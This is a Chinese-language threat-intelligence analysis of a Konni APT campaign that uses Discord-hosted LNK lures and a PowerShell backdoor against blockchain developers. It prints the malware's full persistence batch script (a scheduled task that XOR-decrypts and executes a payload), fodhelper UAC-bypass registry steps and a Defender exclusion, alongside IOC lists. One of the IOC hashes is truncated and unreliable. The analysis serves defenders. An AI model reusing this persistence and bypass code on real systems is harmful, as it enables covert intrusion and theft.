# [APT] Konni APT 利用 Discord 投递混合 LNK 压缩包与 AI 生成 PowerShell 后门定向攻击区块链开发者案

* **攻击类型**：APT 鱼叉式网络钓鱼 / 定向社会工程攻击（利用 Discord 托管链接投递含 PDF 诱饵与恶意 LNK 快捷方式的 ZIP 压缩包，结合 AI 辅助生成 PowerShell 后门、UAC 绕过与合法远程监控工具 SimpleHelp 部署）
* **活跃时间与地区**：2025 年 10 月（早期变种样本上传至 VirusTotal）至 2026 年 1 月（Check Point Research 于 2026-01-22 公开披露）；亚太地区为主，突破以往聚焦韩国的传统目标范围，扩展至日本、澳大利亚与印度等国的软件开发与区块链工程团队
* **涉事软件与样本**：
  * **诱饵压缩包与快捷方式**：`Credential_Verification_System.zip`，内含 PDF 诱饵 `Summary.pdf` 与恶意快捷方式 `Credential Verification System.docx.lnk`（另有历史沿用诱饵名 `Avinash_CV.lnk`）；LNK 释放并打开伪装 DOCX 文档 `CrEdEntIaL VerIfIcAtion SySTEM.doCx`（冒充区块链与加密项目技术需求文档，如 AI 交易机器人需求 `"Requirements"`、区块链凭证验证平台 `"Blockchain Credential Verification Platform"` 等）
  * **恶意载荷与持久化组件**：CAB 归档 `KBm.cab`、第一阶段批处理 `WZNwE.bat`、第二阶段批处理 `mKIftBn.bat`、加密 PowerShell 后门 `zVJs.ps1`（硬编码项目 UUID `f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61`、全局互斥体 `Global\SysInfoProject_f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61`）、UAC 绕过 32 位可执行文件 `rKXujm.exe`（早期变种为 `uc.exe`）、早期变种组件（`start.vbs`、`simi.bat`、`schedule1.bat`、`OneDriveUpdate.ps1` 及 64 位下载器 `OneDriveUpdater.exe`）、合法远程监控与管理（RMM）工具 `SimpleHelp`
  * **伪装计划任务与路径**：工作目录 `C:\ProgramData\VljE\`；计划任务名 `OneDrive Startup Task-S-1-5-21-3315426051-1901789636-3309192473-4545`
  * **C2 域名与 IP**：载荷托管 `cdn.discordapp.com`；C2 域名 `filetrasfer.wuaze[.]com`、`goldenftp.rf[.]gd`、`plaza.xo[.]je`、`gabber.42web[.]io`、`humimianserver.kesug[.]com`、`drone.ct[.]ws`；IP `46.4.112[.]56`、`192.144.34[.]77`、`192.144.34[.]40`、`34.203.111[.]164`、`223.16.184[.]105`
  * **SHA-256 哈希**：
    * ZIP：`c79ef37866b2dff0afb9ca07b4a7c381ba0b201341f969269971398b69ade5d5`、`c040756802a217abf077b2f14effb1ed68e36165fde660fef8ff0cfa2856f25d`、`f619d63aa8d09bafb13c812bf60f2b9189a8dc696c7cef2f246c6b223222e94c`、`b411fbe03d429556ced09412dd26dc972ee55cff907bfdb5594fe9e3f1c9f0b2`、`fcc9b2ac73a0ca01fb999e6aa1a8bdbd89e632939443bcc9186ae1294089123e`
    * LNK：`39fdff2ea1a5e2b6151eccc89ca6d2df33b64e09145768442cec93a578f1760c`、`26356e12aae0a2ab1fd0ec15d49208603d3dd1041d50a0b153ab577319797715`、`a1d4272ec0ce88f9c697b2f1ad9a83c9e64120b5ee21688365af9`、`856ac810f4a00a7e3fa89aec4c94cc166ae6ccf06c3557e9694f8639223ce25d`、`e57fa2d1d3e2bff9603ce052e51a8d6ee5c6d207633765b401399b136249ca35`、`c94e58f134c26c3dc25f69e4da81d75cbf4b4235bcfb40b17754da5fe07aad0a`、`3b67217507e0c44bd7a4cfafed0e8958d21594c98eec43a999614815a7060410`
    * CAB：`de75afa15029283154cf379bc9bb7459cbcd548ff9d11efe24eb2fde7552af07`、`8647209127d998774179aa889d2fcc664153d73557e2cca5f29c261c48dd8772`
    * Scripts：`b958d4d6ce65d1c081800fc14e558c34daff3b28cdd45323d05b8d40c4146c3c`、`b15f95d0f269bc1edce0e07635681d7dd478c0daa82c6bfd50c551435eba10ff`、`c2ec24dea46273085daa82e83c1c38f3921c718a61f617a66e8b715d1dcc0f57`、`fb9f16a8900bae93dd93b5d059a0d2997c1db7198acf731f3acf1696a19eeead`、`c3c8d6ea686ad87ca2c6fcb5d76da582078779ed77c7544b4095ecd7616ba39d`、`af8ca986a52e312fb85f97b235e4b406d665d7ac09cbdb5e25662d4c508ebad4`、`ec8c191ad171cf40461dc870b02f5c4e9904f9fec1191174d524b1fb3cbde47f`、`738637fcb82920f418111c0cd83d74d9a0807972a73abfbdc71b7446e5bd6a9d`、`159f81fc57399186503190562f28b2dd430d8cc07303e15e2ec60aee6bca798c`、`eec55e9a7f27f2ecaba71735fbd636679783ff60d9019eabf8216beebd47300b`、`20e61936144822399149e651da665eb67b16e90ec824dac3d9eec8a4da42fdd2`、`851695cb3807a693aae25c8b9ade20a90eaea6802bc619c1d19d121a92aef7a0`、`1ebc4542905c8d4fd8ac6f6d9fadeef51698e5916f6ce1bcc61dcfdea02758ec`、`48585baa9f1c2b721bb8c4fbd88eff65f8fa580a662aadcd143bc4fda6590156`
    * Executable：`f8e86693916be2178b948418228d116a8f73c7856e11c1f4470b8c413268c6c8`、`64e6a852fc2e4d3e357222692eefbf445c2bd9ba654b83e64fe9913f2bb115cc`、`26a01ffa237241e31a59f1ff4d62a063f55c97598732d55855cce18b8b27b2d6`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（区块链项目资料伪装与 Discord 链接投递）

* **行为序列与强迫交互**：
  1. 朝鲜关联组织 Konni 将目标转向日本、澳大利亚、印度等亚太地区的软件开发者与工程团队，重点锁定具备区块链与加密货币基础设施访问权限的人员。
  2. 攻击者精心制作外观高度逼真的区块链与加密项目文档作为诱饵，文档内容涵盖系统架构、技术栈（如 Polygon、Solidity + Hardhat、Next.js + Wagmi、IPFS/Pinata、Vercel 等）、开发周期、预算以及交付里程碑。
  3. 攻击者通过未知社工接触渠道向目标开发者发送托管在 Discord CDN（`cdn.discordapp.com`）上的压缩包下载链接，诱使受害者下载名为 `Credential_Verification_System.zip` 的项目资料包。
* **真实诱骗原话 / 界面文案**：

> **【诱饵项目需求文档正文原文】**
> * `"Requirements - Project Overview - Build an AI trading bot for Windows PC - Trades BTC and ETH (spot/futures) - Focused on live price tracking, automated signals, and execution - GUI-based interface for easy monitoring"`（需求——项目概览——为 Windows PC 构建 AI 交易机器人——交易 BTC 与 ETH 现货/合约——聚焦实时价格追踪、自动化信号与执行——用于便捷监控的 GUI 界面）
> * `"Blockchain Credential Verification Platform - A trusted way for companies to issue and verify digital credentials on-chain."`（区块链凭证验证平台——供企业在链上签发与验证数字凭证的可信方案。）
>
> **【原文转述话术】**
> * 诱饵文档伪装成合法项目技术资料，包含项目架构、技术栈、开发时间表，部分案例中还包含项目预算与交付里程碑，以此吸引具备区块链资源权限的工程团队查收打开。

![阶段 1 实景（报告原图）：两份区块链主题诱饵文档展示——左侧为 Windows PC 版 AI 交易机器人功能需求，右侧为区块链凭证验证平台技术架构与 3 个月开发路线图](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_8b0dad88.png)

#### 阶段 2：诱导解压与双击伪装快捷方式（ZIP 混合 LNK）

* **行为序列与强迫交互**：
  1. 受害者从 `cdn.discordapp.com` 下载并解压 `Credential_Verification_System.zip`，压缩包内包含两类文件：一份正常的 PDF 诱饵文档 `Summary.pdf` 与一个伪装成 Word 文档的双扩展名 Windows 快捷方式 `Credential Verification System.docx.lnk`。
  2. 受害者在隐藏扩展名的默认桌面环境下双击 `Credential Verification System.docx.lnk`，快捷方式静默启动内嵌 PowerShell 加载器。
  3. PowerShell 加载器将 LNK 内部使用单字节 XOR 编码隐藏的两个文件解码释放至磁盘：一份伪装 Word 文档 `CrEdEntIaL VerIfIcAtion SySTEM.doCx` 与一个 CAB 归档文件 `KBm.cab`。
  4. 脚本随即自动打开 `CrEdEntIaL VerIfIcAtion SySTEM.doCx` 在前台展示正常项目文档内容以分散受害者注意力，同时在后台解压缩 `KBm.cab` 并执行其中首个批处理脚本 `WZNwE.bat`（注：早期 2025 年 10 月变种则由混淆 PowerShell 从远程服务器拉取 `start.vbs`、`simi.bat`、`schedule1.bat`、`uc.exe` 与 `OneDriveUpdater.exe` 分步执行）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 2 实景（报告原图）：Konni 攻击链全流程示意图——从 Discord 下载 ZIP 到 LNK 释放打开 DOCX 诱饵及 CAB 内置脚本和 UAC 绕过组件](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_fc1fc6d2.png)

#### 阶段 3：后台持久化、环境对抗与 UAC 提权绕过

* **行为序列与强迫交互**：
  1. 批处理脚本 `WZNwE.bat` 在 `C:\ProgramData\` 下创建暂存目录 `VljE`，将加密的 PowerShell 后门 `zVJs.ps1` 与第二阶段批处理 `mKIftBn.bat` 移入该目录。
  2. 脚本注册伪装成合法 OneDrive 启动任务的每小时计划任务 `OneDrive Startup Task-S-1-5-21-3315426051-1901789636-3309192473-4545`，该任务以内联 PowerShell 命令读取 `zVJs.ps1` 并用单字节密钥 `Q` 进行 XOR 解密后在内存中执行；随后脚本尝试启动旧版遗留文件 `C:\ProgramData\OneDriveUpdater.exe` 并自我删除以抹除初始执行痕迹。
  3. 解密后的 `zVJs.ps1` 启动后先执行反分析与沙箱逃逸检测：核验宿主硬件最低阈值、扫描 IDA/Wireshark/Procmon 等分析监控进程，并持续监测鼠标活动，要求达到最低点击次数才继续运行，否则立即退出。
  4. 随后通过创建全局互斥体 `Global\SysInfoProject_f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61` 确保单实例运行，并按当前权限分支执行：
     * **User 权限分支**：利用 `fodhelper.exe` 注册表劫持（修改 `HKCU\Software\Classes\.thm\Shell\Open\command` 与 `HKCU\Software\Classes\ms-settings\CurVer`）无弹窗绕过 UAC，启动 32 位工具 `rKXujm.exe` 将 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\SystemConsentPromptBehaviorAdmin` 设为 `0` 禁用管理员 UAC 提示，随后转入 Admin 分支。
     * **Admin 权限分支**：清理 `rKXujm.exe`，将 `C:\ProgramData` 加入 Windows Defender 排除列表，并执行 `mKIftBn.bat` 将计划任务替换为高权限版本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（报告原图）：经算术字符编码混淆的 PowerShell 后门载荷代码片段，运行时动态拼接还原字符词典并通过 IEX 执行](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_4a5a26ac.png)

#### 阶段 4：C2 反爬虫绕过通信、远控植入与研发资产收割

* **行为序列与强迫交互**：
  1. 当载荷运行于 **System** 权限分支时，后门直接部署合法远程监控与管理（RMM）工具 `SimpleHelp`（早期 2025 年 10 月变种则由 64 位 PE `OneDriveUpdater.exe` 下载并运行 SimpleHelp 客户端），为操作员提供长期交互式远程访问控制。
  2. 与 C2 通信前，后门针对服务端部署的客户端 AES 反机器人验证机制，自动下载网站同款 AES 实现并重构内嵌 JS 逻辑解密密文，提取会话 Cookie `__test` 从而绕过非浏览器流量拦截。
  3. 认证通过后，后门通过 WMI 查询主板序列号与系统 UUID 拼接并取 SHA-256 前 16 位十六进制字符，叠加硬编码行动标识生成主机 ID，连同当前权限级别、本地 IPv4 地址与用户名定期以 HTTP GET/POST 上报 PHP C2 端（如 `filetrasfer.wuaze[.]com`）。
  4. C2 响应返回 PowerShell 任务代码后，后门将其转换为 ScriptBlock 通过后台作业异步执行，并在运行期间持续轮询进程黑名单；攻击者借此控制开发者终端并窃取区块链基础设施、API 凭据、钱包私钥及加密货币资产。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **第一阶段批处理持久化脚本（`WZNwE.bat` 完整还原）**：
```bat
@echo off
mkdir "C:\ProgramData\VljE"
move "C:\ProgramData\zVJs.ps1" C:\ProgramData\VljE\
move "C:\ProgramData\mKIftBn.bat" C:\ProgramData\VljE\
schtasks /create /sc hourly /mo 1 /tn "OneDrive Startup Task-S-1-5-21-3315426051-1901789636-3309192473-4545" /tr "cmd /c powershell -w h $d=[IO.File]::ReadAllBytes(\"C:\ProgramData\VljE\zVJs.ps1\");$b=[Text.Encoding]::UTF8.GetBytes(\"Q\");for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$b[$i%%$b.Length]};$c=[Text.Encoding]::UTF8.GetString($d);iex $c" /rl limited /ru "%username%" /f
timeout -t 3 /nobreak
"C:\ProgramData\OneDriveUpdater.exe"
del "%~f0"&exit /b
```
* **AI 辅助生成代码特征**：解密后的 `zVJs.ps1` 结构异常工整，模块化分节清晰，顶部附带完整的类工程化说明文档，且代码中直接残留大语言模型面向使用者留下的占位符指引注释：
  * 头部注释：`"This script ensures that only one instance of this UUID-based project runs at a time. It sends system info via HTTP GET every 13 minutes."`
  * 占位符指引注释：`"# <– your permanent project UUID"`（对应硬编码 UUID `f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61`）
* **算术编码字符串混淆**：PowerShell 载荷将字符串拆解为大量整数加减算式（如 `[char](54 - 72 + 45 + 30)`），运行时拼接形成字符词典变量，再按索引拼接并在末段调用 `IEX`（`Invoke-Expression`）动态执行。
* **Fodhelper UAC 绕过与权限关闭**：利用 `HKCU\Software\Classes\.thm\Shell\Open\command` 与 `HKCU\Software\Classes\ms-settings\CurVer` 重定向协议解析，以自提升白名单程序 `fodhelper.exe` 无提示启动 `rKXujm.exe`，修改 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\SystemConsentPromptBehaviorAdmin` 为 `0`。
* **Konni 家族归因演进证据**：本案不仅沿用 `Avinash_CV.lnk` 同名诱饵与模块化 VBS/BAT 链条，其 2025 年 10 月早期变种中的 `start.vbs` 拉起 `simi.bat`、`schedule1.bat` 机制亦与 2024 年 12 月 Konni 历史攻击链高度重合。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Check Point Research (2026): Konni Targets Developers with AI Malware](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware)
